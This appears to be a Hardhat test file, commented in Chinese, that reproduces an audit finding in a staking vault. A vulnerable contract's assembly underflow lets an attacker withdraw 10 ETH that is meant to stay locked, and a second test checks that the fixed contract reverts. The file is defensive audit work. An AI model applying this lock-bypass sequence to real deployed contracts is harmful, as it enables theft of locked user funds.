const { ethers } = require("hardhat");
const assert = require("assert");

describe("Faillapop HIGH-1 PoC（enoughStaked 汇编下溢绕过锁定）", function () {
  it("漏洞版：锁定资金可被绕过取出", async function () {
    const [, attacker] = await ethers.getSigners();

    const BuggyVault = await ethers.getContractFactory("BuggyVault");
    const vault = await BuggyVault.deploy();
    await vault.waitForDeployment();

    // 1. 攻击者质押 10 ETH
    await vault.connect(attacker).doStake({ value: ethers.parseEther("10") });
    // 2. 锁定 10 ETH（模拟上架锁定，本应不可取出）
    await vault.connect(attacker).doLock(attacker.address, ethers.parseEther("10"));

    const before = await ethers.provider.getBalance(await vault.getAddress());
    console.log("[漏洞版] 锁定前 vault 余额:", ethers.formatEther(before), "ETH");

    // 3. 试图取出已锁定的 10 ETH —— 本应 revert，但下溢绕过校验
    await vault.connect(attacker).doUnstake(ethers.parseEther("10"));

    const after = await ethers.provider.getBalance(await vault.getAddress());
    console.log("[漏洞版] 取出后 vault 余额:", ethers.formatEther(after), "ETH (应 0)");

    assert.strictEqual(after.toString(), "0", "锁定资金应被绕过取出");
    console.log("✓ 复现成功：锁定资金被取出，反欺诈机制失效\n");
  });

  it("修复版：锁定资金无法取出", async function () {
    const [, attacker] = await ethers.getSigners();

    const FixedVault = await ethers.getContractFactory("FixedVault");
    const vault = await FixedVault.deploy();
    await vault.waitForDeployment();

    await vault.connect(attacker).doStake({ value: ethers.parseEther("10") });
    await vault.connect(attacker).doLock(attacker.address, ethers.parseEther("10"));

    let reverted = false;
    try {
      await vault.connect(attacker).doUnstake(ethers.parseEther("10"));
    } catch (e) {
      reverted = true;
    }

    assert.strictEqual(reverted, true, "修复版应回滚");
    const bal = await ethers.provider.getBalance(await vault.getAddress());
    assert.strictEqual(bal.toString(), ethers.parseEther("10").toString(), "锁定资金应保留");
    console.log("✓ 修复验证成功\n");
  });
});
